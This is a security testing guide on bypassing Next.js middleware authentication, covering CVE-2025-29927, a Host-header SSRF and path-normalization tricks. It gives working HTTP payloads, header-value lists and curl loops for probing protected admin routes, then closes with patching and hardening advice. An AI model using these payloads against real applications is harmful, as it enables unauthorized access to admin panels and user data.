# Next.js Middleware Authentication Bypass

## Overview

Next.js middleware runs at edge before route handlers, making it common location for auth checks and request filtering. Multiple vulnerabilities in Next.js path resolution and internal header handling have allowed attackers to bypass middleware entirely — accessing protected routes without authentication. Particularly dangerous because middleware is often sole auth layer for entire sections of an application.

## CVE-2025-29927: x-middleware-subrequest Header Injection

**Affected versions**: Next.js < 14.2.25, < 15.2.3

Next.js uses internal header `x-middleware-subrequest` to prevent infinite middleware recursion. When this header is present with correct value, middleware execution is skipped entirely. Header value must match middleware's file path in project.

**Exploitation:**

```http
GET /admin/dashboard HTTP/1.1
Host: target.example.com
x-middleware-subrequest: middleware
```

If middleware is defined in root `middleware.ts`:

```http
x-middleware-subrequest: middleware
```

If middleware is in `src/` directory:

```http
x-middleware-subrequest: src/middleware
```

For Next.js versions that chain value with colons (recursion depth tracking):

```http
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

**Detection methodology:**

1. Identify route protected by middleware (e.g., `/admin` redirects to `/login`)
2. Send request with `x-middleware-subrequest: middleware` header
3. If protected page is returned instead of redirect, bypass is confirmed

```http
# Without bypass header — middleware redirects
GET /admin HTTP/1.1
Host: target.example.com

HTTP/1.1 307 Temporary Redirect
Location: /login

# With bypass header — middleware skipped
GET /admin HTTP/1.1
Host: target.example.com
x-middleware-subrequest: middleware

HTTP/1.1 200 OK
# Admin page content returned
```

**Variations to try for header value:**
- `middleware`
- `src/middleware`
- `middleware:middleware:middleware:middleware:middleware`
- `src/middleware:src/middleware:src/middleware:src/middleware:src/middleware`
- `pages/_middleware` (Pages Router older convention)

## CVE-2024-34351: SSRF via Host Header in Server Actions

**Affected versions**: Next.js < 14.1.1

When server action issues redirect, Next.js constructs redirect URL using `Host` header from incoming request. Attacker can inject malicious `Host` header to cause server to fetch from attacker-controlled domain:

```http
POST /api/action HTTP/1.1
Host: attacker.example.com
Next-Action: action_id_here
Content-Type: multipart/form-data; boundary=----
```

This can steal response body of server-side redirects, potentially including authentication tokens or sensitive data embedded in redirect URLs.

## Path Normalization Bypasses

Next.js middleware applies to paths matching configured `matcher` pattern or default (all paths except `_next/static`, `_next/image`, `favicon.ico`). Path normalization differences between middleware matcher and actual router create bypass opportunities.

### /_next/ Path Prefix Bypass

Requests to `/_next/*` paths are excluded from middleware by default. Path traversal within this prefix can reach protected routes:

```http
# Middleware applies to /admin — redirects to login
GET /admin HTTP/1.1
Host: target.example.com
# Response: 307 redirect to /login

# Path traversal via /_next/ — middleware does not run
GET /_next/../admin HTTP/1.1
Host: target.example.com
# Response: 200 OK (admin page, middleware bypassed)
```

**URL-encoded variants:**

```
/_next/%2e%2e/admin
/_next/..%2fadmin
/%5fnext/../admin
```

### Locale Prefix Injection

When i18n is configured, Next.js processes locale prefixes before middleware. Injecting unexpected locale values can cause middleware matcher to miss path:

```http
# Normal protected path
GET /admin HTTP/1.1

# Locale prefix injection — path doesn't match middleware matcher pattern
GET /fr/admin HTTP/1.1

# Fake locale that resolves to the same page
GET /x-default/admin HTTP/1.1
```

### Trailing Slash Normalization

Middleware may match `/admin` but not `/admin/` (or vice versa), depending on `trailingSlash` configuration:

```http
# Middleware matches /admin
GET /admin HTTP/1.1
# Response: 307 redirect (middleware fires)

GET /admin/ HTTP/1.1
# Response: 200 OK (middleware may not match trailing slash)
```

## Detection Methodology

### Step 1: Identify middleware-protected routes

Browse application normally and note which routes redirect to login or return 401/403. These are likely protected by middleware.

### Step 2: Test x-middleware-subrequest bypass

```bash
# Test common header values
for value in "middleware" "src/middleware" \
  "middleware:middleware:middleware:middleware:middleware" \
  "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware" \
  "pages/_middleware"; do
    echo "Testing: $value"
    curl -s -o /dev/null -w "%{http_code}" \
      -H "x-middleware-subrequest: $value" \
      "https://target.example.com/admin"
    echo
done
```

### Step 3: Test path normalization variants

```bash
# Test path traversal via /_next/
for path in "/_next/../admin" "/_next/%2e%2e/admin" \
  "/%5fnext/../admin" "/admin/" "/admin.html" "/admin.rsc"; do
    echo "Testing: $path"
    curl -s -o /dev/null -w "%{http_code}" \
      "https://target.example.com$path"
    echo
done
```

### Step 4: Compare response behaviors

Successful bypass shows protected content (200 with page body) instead of middleware action (redirect, 401, or custom error). Compare response body lengths — 200 response with much longer body than redirect indicates full page was served.

## Validation and Impact

**CONFIRM:** Send request to middleware-protected route with `x-middleware-subrequest` header. Receiving protected page content (200 OK) instead of redirect (307) or error (401/403) confirms bypass.

**EXPLOIT:** Access admin dashboards, user management panels, or any route that relies solely on middleware for authentication. If server-side route handlers (API routes, server components, server actions) also lack authentication checks, full unauthorized access is achieved.

**Severity:** **P1** when middleware bypass achieves admin access or exposes user data. Bypass affects all routes protected by middleware — it is not limited to single endpoint.

## Key Takeaways

- Middleware should never be sole authentication layer. Server-side route handlers, API routes, and server components must independently verify authentication.
- `x-middleware-subrequest` header is internal implementation detail that should be stripped by reverse proxies. WAF rules can block this header as defense-in-depth.
- Path normalization bypasses are recurring theme in Next.js — gap between how middleware matcher resolves paths and how router resolves them creates bypass windows.
- Update to Next.js >= 15.2.3 (or >= 14.2.25 for v14) to patch CVE-2025-29927. Verify patch by testing bypass manually after upgrading.
- For defense-in-depth, configure CDN/reverse proxy to strip `x-middleware-subrequest` header from all incoming requests.
